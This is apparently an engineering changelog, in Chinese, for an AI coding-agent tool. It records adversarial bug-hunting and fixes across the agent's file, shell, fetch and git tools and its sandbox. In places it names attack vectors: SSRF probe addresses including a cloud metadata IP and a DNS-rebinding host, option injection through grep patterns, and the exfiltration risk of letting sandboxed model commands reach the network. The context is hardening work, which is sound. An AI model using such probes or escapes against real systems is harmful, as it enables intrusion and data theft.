| **非法参数静默回落（P2）** | `max_nodes: 0` / 负数被当成「用缺省 40」，模型不知道参数没生效（与 `monitor` 的负数超时同一类） |

另：`module`/`who-imports` 缺 `path` 时把「缺参数」说成了「索引里没有」。

**修法**：`归一路径()` 只去噪不猜测；真不存在时把**原文与归一化后**都摆出来；非正整数报错；缺参数单独报。

**判据**：`[AC-38]` 6 条，**变异 5 处实跑变红**。其中 **1 处第一版不红**（只测了失败路径，补了一条「`./` 前缀要返回真内容」）。

**未修**：`stats` 不吃 `path`（本就该全局）· `flow` 的 `max_nodes` 没设上限（`truncated` 会如实标注）。

### `U-18` 薄覆盖四件套对抗测试 ✅（2026-11-27，7 条）

`monitor`/`notify`/`task_stop`/`worktree` 是全仓**真调用最少**的四个（各 1–2 次）。面小，
但错都属于「工具不报错、模型却按错的假设往下走」那一类。

| 工具 | 缺陷 | 现场 |
|---|---|---|
| `monitor` | **超上限静默截断**，还劝一句做不到的话 | 要 26 分钟 ⇒ 静默按 10 分钟等、**真等满 600 秒**，然后说「要更长等待请加大 timeoutMs」——**它已在顶点** |
| `monitor` | 负数被 `Math.max(0,…)` 静默归零 | `-5` ⇒ 回「0ms 内没有变化」，模型不知道自己传错了 |
| `notify` | **截断不告知** | `send` 把正文截到 400，工具只回「已发」⇒ 模型以为收件人看到了 1000 字全文 |
| `notify` | 只判 `body === ''` | 纯空白照发（「别发空气球」这条判据里，空白与空是同一回事） |
| `task_stop` | **ID 形态不一致 + 失败是 `success`** | `task_list` 用 `bash:task-1`、本工具只认 `task-1` ⇒ 传进来得到「不存在」且 `kind=success`，模型以为「停过了」 |
| `task_stop` | 空 ID 也 success | 回「任务  不存在」，模型不知道参数错了 |
| `worktree` | **错误里端 argv，把噪音当原因** | 脏树失败 ⇒ `Command failed: git worktree remove /…`，而 git 的 `fatal:` 被截掉；改取 stderr 后**首行是进度噪音** `Preparing worktree…` |
| `worktree` | 同一棵树两个路径 | `add` 回显 `/tmp/…`、`list` 给 `/private/tmp/…` |

**判据**：`[AC-34]`~`[AC-37]` 共 10 条，**变异 9 处实跑变红**。其中 **2 处第一版不红**（判据太弱，已补钉）：
`toContain` 在 `/private/tmp` vs `/tmp` 上会假通过（改成**按整行**比）；脏树那条走不到「端 argv」的分支
（补一条**非脏**的 git 失败：分支已存在）。

**未修**：`monitor` 盯目录也算「变化」（语义成立但没在描述里说清）· `notify` 空 title 仍被替成 `daluo`（有文档）。

### `U-17` `web_fetch` 对抗性测试 ✅（2026-11-27）

**先确认安全面是扎实的**（记下来免得重查）：`assertFetchableUrl` 只是 URL 形态校验（只认 http/https），
**真正的 SSRF 闸在 `resolvePublicHost`**（解析后校验，防 DNS rebinding）。实测 `localhost`/`127.0.0.1`/
`::1`/`10.0.0.1`/**`169.254.169.254`（元数据地址）** 全拒，`127.0.0.1.nip.io`（rebinding 经典手法）也拒；
重定向逐跳重新校验。**「私网能过」是误解** —— 名字带 ssrf 的函数只是解析器，闸在解析之后。

**挖到 2 条，共同形态是「最有用的那部分信息被丢掉」**：

| 缺陷 | 现场 |
|---|---|
| 非 2xx 只回 `HTTP 404`，**正文被丢** | 而 API 的 `{"error":"invalid token"}` 恰恰在那里 ⇒ 模型只能换 URL 瞎试 |
| 服务端**不给 Content-Type** ⇒ 直接当文本 | 实测一段 PNG 字节（含 NUL）被原样当「文本」返回给模型 |

**修法**：错误正文带上（**上限 800 字符**，不被一页错误 HTML 灌爆）· 没声明时按内容嗅探（判据与 `read` 同款：含 NUL 即二进制）。

**判据**：`[AC-33]` 5 条，**变异 3 处实跑变红**。

**未修**：声明了 `text/plain` 却发二进制的服务端仍当真文本（不信它就等于不信所有 Content-Type）。

### `U-16` `git_commit` 对抗性测试 ✅（2026-11-27）

**为什么先挑它**：唯一会**写进 git 历史**的工具，出错代价最高。

**结构性授权确认是稳的**（真仓夹具实测）：归属外路径被拒 · 本会话没写过文件时**整体拒绝**
（不吃「已暂存的随便提」这条后门）· 敏感文件 fail-closed 且有白名单出口 · **部分暂存真的只提点名的路径**
（用户 index 里别的还在）· unborn HEAD 首提交 / 中文+空格路径 / 绝对路径 / 多行 message 全正常。

**挖到 1 类缺陷（正是最影响使用的那类 —— 错误消息不能据以行动）**：
第一版把 `execFile` 的原始 error 拼进消息 ⇒ 模型看到
`… | exit code: 1 | Command failed: git -c core.quotePath=false commit …`（含它**没写过的**参数）；
**钩子静默失败时更是只有 `exit code: 1`** ⇒ 模型唯一能做的就是**重试同一条**。
与 `bash` 的 `exit code: ENOENT`、`glob` 的 `Command failed: rg …` 同一类。

**修法**：按 `stderr`/`stdout` 与实际钩子文件分四类——路径不在仓库里 / 没有可提交的改动 /
**被钩子拦下**（点名哪个钩子 + 摆出它的话 + 明说「重试同一条没用」）/ 其余取 stderr 首行。

**判据**：`[AC-32]` 4 条，**变异 4 处实跑变红**。

**未修**：钩子归因靠「仓库里存在可执行钩子」，若失败与它无关（如磁盘满）会指错——比「只说 exit code」好，但不精确。

### `U-15` `glob` 对抗性测试 ✅（2026-11-27）

**2 条，都属于「模型会据此得出错误结论」**：

| 缺陷 | 现场 |
|---|---|
| 错误消息是**裸的 rg 命令行**（含它没写过的默认排除） | `Command failed: rg --files … --glob !**/node_modules/** …` —— 看不出是模式错、路径不存在还是没权限 |
| **默认排除静默清空结果** | `node_modules` 下的 glob 返回 `[]` ⇒ 模型读成「那里没有文件」，而文件都在 |

**修法**：错误按 stderr/errno 分四类各给出路；空结果且 pattern 点名了被排除目录时，再跑一次数出被挡多少并用 `notice` 说破（**只用一个 include glob** —— rg 的多个 `--glob` 是「或」关系，第一版因此假阳性）。

**判据**：`[AC-31]` 5 条，**变异 4 处实跑变红**。

**工程教训**：在 `/** */` 注释里写 `**/` 会**提前闭合注释**（`**/` 含 `*/`）—— 这轮踩了两次，仓里没有闸盯这个。

**未修**：符号链接**不可见**（rg 缺省不跟随，而 `edit` 会 `realpath` 跟随 —— 两边口径不一致）。

### `U-13` `write` 对抗性测试 ✅（2026-11-27）

**为什么挑它**：只有 30 行（全委托 `原子写文件`），但它是**整份覆盖**的工具 —— 写坏一次就少一份文件。

**3 条 P1，共同形态是「`kind: success` 而磁盘事实与用户以为的不一样」**：

| 缺陷 | 现场 |
|---|---|
| 写**悬空软链** | `kind=success`，而**链接被换成普通文件、目标从没被创建**（`realpath` 失败 fallback ⇒ `rename` 换掉链接目录项） |
| 写 **444 只读文件** | `kind=success`、内容变了、mode 仍 444（`rename` 只要**目录**写权限，`writeFile` 本该 EACCES 的写入「成功」了） |
| 权限位被 **umask** 掩 | `writeFile` 的 `mode` 参数会被 umask 再掩一次 ⇒ umask 077 下静默从 0644 变 0600 |

**修法**：悬空链 **报错**（不按 `readlink` 解析后写 —— 那要让 `isWithinDir` 对悬空链也解析，
否则工作区内悬空链可指到工作区外，**修好写入目标的那一刻就是沙箱逃逸**）· 只读 `(mode & 0o222) === 0` 报错 ·
`chmod(tmp, 旧mode)` 后再 `rename`。

**判据**：`atomic-write.test.ts` `[AC-30]` 3 条（悬空链报错且链在/目标不建 · 只读报错且内容不变 ·
**三档 umask**（022/077/002）下权限恒 755）。**变异 3 处逐个实跑变红**。
旧 mode 判据只在 umask 022 下成立 —— 把「环境缺省」当不变量，既漏 bug 又在严格 umask 的机器假红。

**余 6 条 P2/P3 入册**：FIFO/目录报错带内部 tmp 路径 · 硬链接拆链 · 属主/xattr 不保留 ·
无 `fsync` · 跨进程无锁 · `清老tmp` 会扫到用户同形文件。

### `U-12` `read` 对抗性测试 ✅（2026-11-27，两轮）

**为什么挑它**：用得最多的一批工具（37 次真调用），而它的错**最难发现**——工具不报错，
但**模型看到的内容与磁盘不一致**，模型据此往下推理。

**挖出的缺陷（1 条 P1 + 修完的连带同步）**：工具描述承诺「照 `nextOffset` 接力可无重叠无空洞拼回全文」，
**但第一版做不到**：`lineModel` 去掉尾部空元素 ⇒ `join('\n')` **丢掉窗口末行的换行** ⇒
**每个段边界少一个 `\n`**。实测：194400 字节的文件照协议拼出来 **194398 字节** ——
看着像读完了，内容已和磁盘不一致。

**修法（契约变更）**：分段读与截断读的正文改成**源文件那几行的逐字节切片**（段末带换行）⇒
**首尾相接即原文**，拼接方不必知道内部是行。`hint` 与 description 都写明「段末已带换行，别自己补」，
并说清「分段读行尾归一化为 `\n`、整读是原文不归一化」。
`spec/result-budget.md` 的「无重叠无空洞」判据从 `join('\n')` 改成 `join('')`（同 commit）。

**判据**：`read-file.test.ts` 新增 6 条（多段首尾相接逐字节等于原文 · 分段窗口以换行收尾 ·
单行窗口给「行+换行」· 越界仍空串 · **整读 CRLF 逐字节保真** · **hint 措辞**）；
4 条按旧契约写的断言同步更新（含 CRLF 那条）。**变异 5 处全红**——
其中「整读也走分段路径」「hint 去掉措辞」两处第一版**不红**（审查者点名，已补钉）。

**已核实的其他性质（都没问题，记下来免得重查）**：`bytes` 用磁盘字节数（中文 13 字节 ✓）·
`lines` 是全文行数 · 二进制（含 NUL）拒绝并给 `strings` 出口 · 无声明 GBK **如实说「可能乱码」** ·
有 `<meta charset=gbk>` 能正确解码 · `limit` 上限与「大文件须 offset+limit」都拦得住。

**余 1 条 P2 入册**：单行恰好 100000 字符 + 尾换行时，截断信封会略超自定 cap 且 `nextOffset` 指向空读。

### `U-11` `edit` / `multiedit` 对抗性测试 ✅（2026-11-27，两轮，修 8 条）

**为什么挑它**：`bash`/`grep` 测完了，而 `edit` 有**降级匹配**（`精确 → 行尾空白 → 两侧空白 → 缩进归一 → 标点归一`），
「猜」的成分最多，**写错文件比读错更伤**。

**两轮挖出 2 P0 + 5 P1 + 1 P2**，而当时 31 条判据**全绿**：

| 级别 | 缺陷 | 后果 |
|---|---|---|
| **P0** | 降级匹配 + `old` 带尾换行 ⇒ `n` 用未剥的行数 | **静默吞掉匹配段之后一整行** |
| **P0** | `new_string` 里的 `$&`/`$$`/`$'`/`` $` `` 被 `String.replace` 当替换模式 | 静默写成错内容（且 `replace_all` 是字面量，同一工具两套语义） |
| **P0** | 认不出的编码静默按 UTF-8 写回 | **GBK 文件整份变乱码** |
| P1 | `缩进归一` 整行替换 | Python/Makefile **缩进丢失** |
| P1 | `multiedit` 读在锁外 | 并发 **lost update** |
| P1 | 编辑符号链接 | 链接被换成普通文件、**真身没改** |
| P1 | 精确路 `old` 带尾换行、`new` 不带 | 下一行被粘上来 |
| P2 | 空 `old_string` + `replace_all` | `abc` → `a-b-c-` |

**修法要点**：两侧对称剥尾换行 · `替换首处()` 按字面量插入 · 与 `read` 同一套字符集
（`解码可写回` 认不出就 **fail loud 且一个字节不动**、按原编码写回、**BOM 补回**）· 降级路补回左侧缩进 ·
`multiedit` 读-改-写整段进同一把锁（多文件按规范路径排序取锁防死锁）· `realpath` 后写 ·
空串 fail loud。

**判据**：`edit-cascade.test.ts` **+26 条**（`[AC-21]`~`[AC-28]`），全部落到**磁盘字节**上
（`readFileSync(...).equals()` 断言「一个字节都没动」、`lstatSync().isSymbolicLink()`、
`Promise.all` 真并发）。**变异 12 处逐个实跑变红**，其中 **5 处第一版不红**（修复当时完全不可证）。

**余 4 条如实入册**：多文件 multiedit 混编码整体拒（保守）· Latin-1 的 `0x80–0x9F` ·
降级路 `replace_all` 重叠窗口（既有问题）· 悬空软链（`edit` 到不了、`write` 到得了）。

### `U-10` `bash` 工具对抗性测试 ✅（2026-11-27，四轮，已修 18 条）

**怎么做的**：给审查者一个能**真跑**的探针（直接调 `bashTool.run`，打完整结果形状），
用 Claude Code 以「敌对用户 + 真跑」挑错。**一轮就挖出 6 条 P1 + 1 条 P0 + 6 条 P2** ——
而此前 `bash` 有 43 个测试文件、66 次真调用，**全部是绿的**。

**最终：四轮对抗、20+ 条缺陷、已修 18 条**。每修一组都让 Claude Code 复测一次（这是用户的明确要求），
每轮它都能再挖出新的。判据从 0 增到 **+30 条**，变异验证 **20+ 处逐个实跑变红**（含 6 处第一版「不红」的补钉）。

**第一轮已修 5 条**（变异 7 处全红）：
1. **P0 级进程泄漏**：`task_stop` 报 `{stopped:true}`，忽略 SIGTERM 的孙进程以 PPID=1 活着。
   根因两处——`stop()` 没有子孙快照（前台早有）+ `close` 回调 `clearTimeout` 掉了 SIGKILL 定时器
   （补刀在最需要它的场景里永不触发）。判据落在 **`ps`** 上，不是 task_list 状态。
2. `2>&1` / `&>` 里的 `&` 被当段分隔符 ⇒ `grep … 2>&1` 的 1 被判失败（**同一语义加不加 `2>&1` 结论相反**）。
3. wrapper 带值选项没跳 ⇒ `timeout -s KILL 5 grep` 的末段被认成 `KILL`。
4. spawn 失败 / 被信号杀死都伪装成 `exit code: ENOENT` / `exit code: null` —— 模型会去怀疑命令本身。
5. 多字节在 chunk 边界被切断（**静默数据损坏**：30 万「中」字里 70 个 U+FFFD）⇒ 改 `StringDecoder`。

**第二至四轮又修 13 条**：管道式验证被当通过（完成门+波次门同源拒收、`handedOff` 结构化事实）·
非 git 目录的 `git diff` 真错误被当「有差异」· 后台拿合并输出当 stderr · 后台 stderr 不进 output（可见性回归）·
长 stderr 滑窗裁掉早期硬错（sticky 样本）· 引号里的真管道（`bash -c` / `$()` / 反引号）·
`readOnly` 单独给出静默失效（fail-open）· 后台非法 workspace 抛异常 · 后台 stdin 永不 EOF ·
超时文案「已超过 0s」· 模型传的 `cwd` 被静默覆盖（现在如实说）· 波次门与完成门不同源。

**余 6 条如实入册（没修，各有理由，见 `spec/tools.md` 的「仍未修」表）**：管道门只治 `|`
（`;` / `||` / 裸 `&` 同类漏洞要另立口径）· `-lc`/`eval` 等漏判 · 交接丢超时前 stderr ·
`cwdNote` 未覆盖后台/plan 三条出口 · 两份 shell `-c` 正则会漂 · 后台合并输出无段头。

### `U-09` 工具能力对照台（`npm run bench:tools`）✅（2026-11-27）

**为什么要固化**：上一轮「和参考项目不分伯仲吗」是**手工**做的（`/tmp` 搭夹具 + 手敲两个 CLI + 手比答案）
⇒ 结论不可复算、每次都要重搭。而那轮手工对照确实挖到两个单测抓不到的真问题（`verify_work` 占 75% 墙钟、
沙箱封 `~/.npm`）—— **这类问题只有真跑才现形**，值得固化成一条命令。

**做了什么**：`scripts/bench-tools.ts` + `spec/tool-parity.md`。
- 5 道题（全部是**真仓库里查真值**：常量、符号数、注释原文、深路径、符号引用面）；
- 判据 = **锚点全中**（可机验、不认「看起来对」）；
- 每题在 `git archive HEAD` 展开的**隔离副本**里跑（49MB/0.5s，不碰工作树）；
- 工具调用次数从**会话日志/事件流**数出来（不是估计）；端点报错认成「错误」而不是「答错」。

**首次读数**：daluo 5/5、28.8s、10 次工具调用；claudecode 5/5、28.8s、13 次 ⇒ **读类任务打平**。

**判据**：`bench-tools.test.ts` 14 条（锚点判定含**子串匹配的已知边界**、答案提取不误删正文、
两种工具计数含坏行容错、端点报错识别、用例集非空锚点自检）。**变异 6 处全红**。

**不进 `npm run check`**（真起 LLM、非确定）——但它的纯函数在 check 里，因为**假读数比没有读数更坏**。

**边界如实记**：用例只有 5 道、全是读类；写类对照（改代码 + 验证）当时是手工做的（U-06/U-07 的读数），
**没**固化。参考实现只有 claudecode（`codex` 端点不通、`dsh` 无 CLI 入口）。

### `U-08` 沙箱放行出网 ✅（2026-11-27，用户拍板「开吧」）

**缺口**：禁网让 `npm install` / `pip install` / `cargo fetch` 全部不可用——真实项目「先装依赖再验证」
是常态，缓存白名单（U-06）只解决「已经装好」的仓。

**落法**：`SandboxOptions.allowNetwork` + `DALUO_SANDBOX_NETWORK=1`（**缺省仍然禁网**）。三个后端各一处：
seatbelt 不写 `(deny network*)`、bwrap 不写 `--unshare-net`、unshare 去掉 `--net`
（**探针固定带 `--net`**——它验「沙箱起不起得来」，与放不放网无关）。
出网时**不再**给 npm 加离线旋钮（否则「放行」与「骗它离线」互相打架）。

**真机读数**：禁网档 `curl registry.npmjs.org` ⇒ `000`；放行档 ⇒ `200`。

**风险如实记**：放开后模型写的命令（可能来自不可信仓库的脚本）**能外发数据、能下任意代码** ⇒
必须是显式选择；**文件面的边界一点没松**（判据钉了 `deny file-write* /Users` 与只读档写全拒仍在）。
判据 +3，变异 2 处全红（写档永远禁网 / bwrap 永远 unshare-net）。

### `U-07` 小改动豁免独立验证 ✅（2026-11-27，用户拍板「改吧」）

**为什么改**：同题对照里 `verify_work` 的独立验证者会话占 **113.8s / 152s（75%）**，而 claudecode
同题总共 17.7s —— 慢的不是工具，是「改两行也要起一次完整验证者会话」。

**口径**（两个前提缺一不可）：
1. 需独立验证的改动**只碰 1 个文件**、**改动行数 ≤ 阈值**（缺省 20 行，`DALUO_VERIFY_SMALL_EDIT_LINES` 可调，`0` = 关闭分级）；
2. **跑过一条成功通过的验证命令**（没有验证命令的小改动仍然是「没验」——那该报 `verificationMissing`，
   不是「自证就算过」）。

**规模怎么算**（保守，宁大勿小）：`edit` 取 `old/new` 行数的较大者；`multiedit` 逐个求和；
`write` **一律标「规模未知 ⇒ 不算小改动」**（它可能整体重写更大的既有文件，入参只有新内容）。

**效果（同一夹具实测）**：T6 152.3s → **60.7s**，且 `verify_work` 调用数 0、改动仍然正确。

**判据**：`completion-guard.test.ts` +7（小改动+已验证 ⇒ 不另起 / 小改动没验证 ⇒ 仍报 / 超阈值 ⇒ 仍要 /
`write` 规模未知 ⇒ 不算小 / 跨文件 ⇒ 不算小 / **恰好 20 行仍算小** / `0` = 关闭分级）。
**变异全红 5 处**（第一版有 2 处不红 —— `write` 用例的内容太小被「行数>0」兜住了，已补强）。

**如实记**：豁免之后验证者不再复核小改动 ⇒ 质量上比原来松，这是**用墙钟换独立性**的显式取舍。

### `U-06` 沙箱把 `~/.npm` 封了 ⇒ npm 系验证全废（真机对照实验，2026-11-27）

**怎么发现的**：做了一次「同一批任务分别交给 daluo 与 claudecode」的对照实验（9 道题、同一夹具、
同 prompt、同 `acceptEdits` 档）。**9 题两边都答对**，但编辑类时间差一个数量级：T6 214.6s vs 17.7s、
T7 **300s 超时** vs 8.8s、T8 83.8s vs 11.7s。

**逐工具拆时间**后最大的一块是 `bash` **78.5s 后失败**：
`npm error Log files were not written ... /Users/zhangzhi/.npm/_logs`。
根因：`deny file-write* (subpath "/Users")` 连 **`~/.npm`** 一起封了 ⇒ **任何 npm/npx 系验证必定失败**。

**两处修法**：
1. `sandbox.ts` 新增 `缓存目录()`：`~/.npm` / `~/.cache` / `~/Library/Caches` 进白名单
   （纯缓存、可丢、不含密钥、不在 PATH 上；`~/.config` / `~/.local` **仍然禁**）。**allow 必须排在 deny 之后**。
2. `env-scrub.ts` 新增 `沙箱内npm环境()`：`npm_config_offline` 等四个旋钮。禁网是设计，但
   「让 npm 知道自己离线」把 **70.4s 的重试退避**变成 **0.3s 的可读错误**。只在沙箱启用时加。

**效果（同一夹具实测）**：T6 214.6s → **152.3s**；T7 300s 超时 → **184.1s 成功**；T8 83.8s → **32.7s**。

**判据**：`sandbox.test.ts` +3（缓存进白名单 / 核心 deny 仍在且 allow 顺序正确 / 只读档不放行缓存）、
`env-scrub.test.ts` +2。**变异全红**：缓存不进白名单 · 缓存 allow 排到 deny 之前 · 只读档也放行缓存 ·
npm 不加 offline。

**仍然差在哪（如实记，不许说打平）**：
- **`verify_work` 的独立验证者会话是最大单项**（T6 占 113.8s / 152s，T7 占 117.3s）——这是
  `A2b-5` 的「独立验证 ≠ 自证」设计，但「改一行」也要付一次完整验证者会话的账。要不要按改动规模分级
  是**产品决策**，已记为待定。
- **禁网仍拦 `npm install` / `pip install`**：修完只让「依赖已装好」的仓能验证。
- **模型回合效率**：T8 修完后工具只占 8s、总 32.7s（claudecode 11.7s），差额在模型回合数上。

### `U-05` `grep` 补齐三种输出模式 + 上下文 + `multiline` + `offset` ✅（2026-11-26）

**起因**（用户：「优化一下我们的工具吧，看看是不是和参考项目们不分伯仲了」）：把四家的工具面拉出来比了一遍。

**参考项目的真实水平**：`codex` **故意只有** `shell` + `apply_patch` 等少数工具（没有 grep/glob/read/edit）；
`deepseek-harness` 的 `grep` 只有 `pattern`/`path`/`include`（**比我们窄**）；`claudecode` 最宽
（`output_mode` 三态 + `-A/-B/-C` + `multiline` + `offset` + `type`）。我们的 `read`/`edit`/`glob`
还带了 CC 没有的（编辑降级匹配 + `instruction`、`exclude`、`respect_git_ignore`、`max_matches_per_file`、
`rg` 缺席时的**非 UTF-8 补扫**）。

**结论**：功能面**大体对齐、个别项还差**（`type` 没做，理由与触发条件写进 `spec/grep-glob.md`），不是「同级」。

**做了什么**：`output_mode`（content / files_with_matches / count）+ `context`/`context_before`/`context_after`
+ `multiline` + `offset`；缺省仍是 `content`（零回归）。

**三轮 Claude Code 对抗审查（真跑探针，不是读代码）挖出 14 个真缺陷，全部修掉并各留判据**：
- 第一轮 5 条：`-` 开头模式被当 rg **选项**（`--files` 静默 0、`--pre=…` 报错）· `count` 数字被 `head_limit`
  截断（300 报成 49）· 相邻命中丢 `before` · 兜底 `multiline` 静默 0 · 兜底搜单文件恒 0；
- 第二轮 4 条：上下文窗口不看**行号距离** · 兜底把命中行当上下文 · 兜底 `multiline` 只给 `s`（丢 `m`）·
  兜底单文件 + `include` 仍 0；
- 第三轮 5 条 + 判据空洞：兜底遇命中行 `break` · 末尾空串当一行 · `after` 用起始行 · 多行命中行只算当前段 ·
  聚合 `offset` **谎报截断** · 聚合丢了非 UTF-8 补扫 · 显式文件 + `include` 两条路不一致 ·
  `submatches` 未展开（content 1 / count 2 自相矛盾）· 兜底搜不存在路径返回 0 · CRLF + `$` 分叉。

**判据**：`grep-glob.test.ts` 新增 `U-05` 六节共 **29 条**（含 `AC-19`/`AC-22` 两组**逐字段对拍**：
同一夹具 rg 路径 vs 兜底路径的 `output` 必须全等）。**14 处变异全红**（逐条记在 `spec/grep-glob.md`）。

**如实记**：`type`（rg 的 `--type`）**没做**——它只对 rg 那条路有意义，兜底要另建「扩展名 ↔ 类型名」
映射表且必然不全，反而制造新的两路分叉；触发条件已写进 spec。

### `U-04` `serve` 收到 SIGTERM 后不退（一次真机观察，根因未定位）✅ 已加兜底（2026-11-26）

**现场**：停旧 `serve` 时，第一次 `SIGTERM` 后它**放掉了 POPO 锁、关掉了端口，但进程活了 2.5 分钟**
（`S` 状态、无任何 socket），第二次 `TERM` 才退。

**复现尝试（4 次，全部 2s 内正常退出）**：①干净实例（无插件装配）②带 POPO 长连接（真连上、
真持锁）③挂一条永续 `/events` SSE ④走 `/plugin-ui` 触发 9 个插件装载。
⇒ **根因未定位**，如实记；没有的东西不修。

**已做**（把它变成自解释且一定退得掉）：`收尾兜底()` —— `stopServeServer` 已 await 过 close + dispose
之后，看 `process.getActiveResourcesInfo()`：还有句柄就挂一个**已 unref** 的 2s 定时器，
到点**点名种类与条数再强制退出**。
用 unref 的理由：它自己不让事件循环存活 ⇒ 正常收尾时永远不会触发（零噪音），
**只有真卡住时才醒来**。诊断也挪进回调（第一版打在收尾后，实测每次 `Ctrl+C` 都刷一行——
正常收尾后确实还挂着 `TCPServerWrap · TCPSocketWrap · Immediate`，但 1s 内自己释放）。

**判据**：`serve.test.ts` +4（无句柄零噪音 / 有句柄点名 + unref + 到点才退 / **源码级接线判据**）。
**变异全红 4 处**：去掉调用（接线判据抓）/ 兜底不 unref / 无句柄也挂定时器 / 把诊断打回收尾之后。

### `U-03` POPO 同机多实例 ⇒ 一条消息回三遍 ✅ 已修（2026-11-26）

**现场**（用户报「为什么我说一个问题，却有多次回复」）：POPO 里说一句，收到**三条一样的「已开新会话」**
和**三种不同口吻的打招呼**；UI 上还冒出「这个会话正被另一个进程写（pid 28554）」。

**查证**：机器上有**三个** daluo 进程（两个 `serve` + 一个 4 小时前的 `daluo chat`），**各自**握着一条到
POPO 长连接服务器的 ESTABLISHED 连接。根因两层：①插件由**每个** daluo 进程装载；②长连接去重是
**进程内**的（`long-connection.ts` 的 `seen`）⇒ 跨进程无效。**不是 POPO 重复投递。**

**修法**（`spec/popo-channel.md` 决策 7）：`instance-lock.ts` 跨进程实例锁（`open('wx')` 原子抢 + 同 pid 幂等 +
死锁回收 + 写后回读 + 回收前复核 + release 有主）；抢不到就**让路**——不建连接、状态面新增
`held-elsewhere` / `heldBy`、日志出声；关通道放锁；让路挂 60s 有界重试（不必重启）。

**判据**：`instance-lock.test.ts` 16 条（含**真起 4 个 node 子进程同时抢 ⇒ 恰好 1 个拿到**、
两个注入点造出的竞态）+ `status.test.ts` 4 条 + `plugin.test.ts` 5 条**装配级**（让路时一条连接都不建）。
**变异全红**：不抢锁 / 让路沉默 / 让路不出声 / 锁不 0600 / release 删别人的锁 / 死锁不回收 /
dispose 不放锁 / 关通道不放锁 / 状态面不给 heldBy / 回收前不复核 / 写后不回读。

**判据（两轮补强后）**：`instance-lock` 16 条 + `status` 4 条 + `plugin` **7 条装配级**
（让路时**连 token 都不取**、让路后 60s 自动接回、59s 时抢不到、关通道放锁、重开又抢回来）。
**变异全红 13 处**：不抢锁 / 让路沉默 / 让路不出声 / 让路时仍建连接 / 锁不 0600 / release 删别人的锁 /
死锁不回收 / dispose 不放锁 / 关通道不放锁 / 状态面不给 heldBy / 回收前不复核 / 写后不回读 / 不挂重试定时器 / 重试间隔改 1s。

**两轮评审各自纠正了我一次**：第一轮 P1-2 让我「在 `stopRuntime` 里放锁」，第二轮证明**那是错的**
（改设置 = 掉锁→重抢，留插队窗口）；第一轮的「同步调用所以没窗口」理由也不成立。现已改为只在
「关通道/清凭据」与 `dispose` 放锁。

**如实记**：①真 pty 的装配级抓不到「两个真进程连 POPO」——需要真凭据与外网，判据用**真子进程抢锁**
+ 假 ctx 真 `apply` 两段拼起来；②让路后接回**最迟约 60s**（不是立刻）；③**升级后必须结束/重启全部
旧 daluo 进程**——旧版本没有锁文件，新进程感知不到它们（一次性动作，写进 `spec/popo-channel.md` 边界）。

### `U-02` 真机缺陷：短会话拖选整块错位 ✅ 已修（2026-11-26，`postmortem/0012`）

**怎么发现的**：用户说「试试」——我用**真 pty + 真 SGR 鼠标序列**跑了一遍（`long` 模式 7 个坐标全中，
说明长会话没问题），换成 `md` 模式（**回复只有十几行、会话比消息区短**）就**整块可见区域都选不中**：
y=5 复制到的是屏上第 24 行那一段，y=12 起什么都不选。

**根因**：顶部补行（内容短于消息区时顶上补空行贴底）在**渲染**那条路减了（`chrome.ts`），
**取点**那条路没减（`selection.ts` 的 `取点`）⇒ 两张尺子。纯函数判据喂的是**算好的坐标**，
所以「坐标算错」这一层从来没被覆盖。

**修法**：①补行公式抽成唯一实现 `顶部补行()`（`screen.ts`，渲染与取点共用）；②「终端行 → 正文行」
抽成纯函数 `屏幕行到正文行()` 并**要求传 `height`**（顺手补上「消息区之外」的下界，否则长会话滚着时
会把看不见的行复制走）；③判据：纯函数 8 条 + **真 pty e2e 1 条**（短会话拖选 ⇒ 假 `pbcopy` 收到那一段；
点顶部补行区 ⇒ 剪贴板不变）。

**变异验证**：`上补` 改回 0 ⇒ e2e 红；`空对话` 分支改回 0 ⇒ 单测红；去掉 clamp ⇒ 单测红。

### `U-02` 余项：双击后拖按词扩展 ✅ 已完成（2026-11-26）

**缺口**：双击只选中**一个词**，继续拖却是**逐字符**跟随 —— 粘出来是半个词；而三击早已有「行模式」。

**落地**（`selection.ts`）：双击记下**锚词区间**（`词锚 = {row, from, to}`，与双击选词同一个 `词边界`），
进入**词模式**；拖动时焦落在目标词的**边界**（往右用词尾、往左用词头），**锚也跟着换到词的另一端** ——
这一条是关键：只动焦会让反向拖把锚词**切出去**（双击 `beta` 往左拖，复制出来是 `alpha ` 而不是 `alpha beta`）。

**与行模式的互斥**：三击进入行模式时清掉词模式；单击 / 点空白取消时两种模式都清。

**判据**：`packages/cli/test/tui-selection.test.ts` 新增 **5 + 4 条**（进词模式 / 往右按词尾 / **往左不丢锚词** +
复制文本 / 跨行往上不丢锚词 / 行尾越界取最后一词 / 取消时清模式 / 三击互斥 / 单击零回归）。
**变异验证 6 处**逐个变红后还原：词模式不生效 · 不按词尾 · 双击不进词模式 · 三击不清词模式 ·
**反向不换锚端** · 前向锚用词尾。

**如实记**：贴边自动滚动时焦也按词界对齐（第二轮审查 P2-c 一并修）；`词边界` 对全角空格的半列取整仍是
既有近似（`P2` 级，未改）。

### `U-02` 阶段 2：折行位图 ✅ 已完成（2026-11-26，`spec/tui-render-layer.md`）

**做了什么**（方案 A，**不做**渲染层重写）：`markdown.ts` 的 `折` 给折出来的续行打**续行哨兵**，
`renderMarkdownToAnsiWithWrap()` 在返回前**剥掉哨兵并给位图**（所以 `renderMarkdownToAnsi` 与屏上
一个字节都不含它）；`screen.ts` 的 `条目块/整块缓存` 改存 `{行s, 折了}`，新增 `bodyLinesWithWrap()`
（`bodyLines` 委托它 ⇒ 同一份行同一份位图）；`selection.ts` 的 `选中文本` 多收 `折行图`，
`use鼠标选中` 复制时传 `bodyLinesWithWrap(...).折了`；`layout.ts` 加 `折行带图/挂标带图`。

**四条已知代价全部解掉**：①恰好满宽的硬换行不再误合并 ②代码框/表格行**恒 false**（边框不会拼进句子）
③英文按词折行的短行也能合并（位图说折过就合并）④源软换行硬化的段不合并。

**实现后两轮审查（2 个 P0 + 6 个 P1，全部已修）**：
- **P0**：`screen.ts` 的流式多段拼接**每段多补一个 `false`**，而 `join('\n')` 不新增行 ⇒ 位图比行多 `k-1` 格
  ⇒ 长度守卫把整张静默降成全 `false` ⇒ **流式期间复制从「满宽近似」退化成「完全不合并」**（比阶段 1 还差）。
  修：去掉段间的 `false`；补「两段 + 残尾」判据（单段测不出来，实测绿）。
- **P1**：表格**兜底分支**（列宽算不出时）仍标续 ⇒ 会把 `│`/`|` 拼进复制文本 → 传 `false` 并补 4 列窄宽用例；
  `选中文本` 缺**位图长度守卫**（不等 ⇒ 回落近似）→ 补上并测住；`bodyLines`「同引用」判据只有 `toEqual`
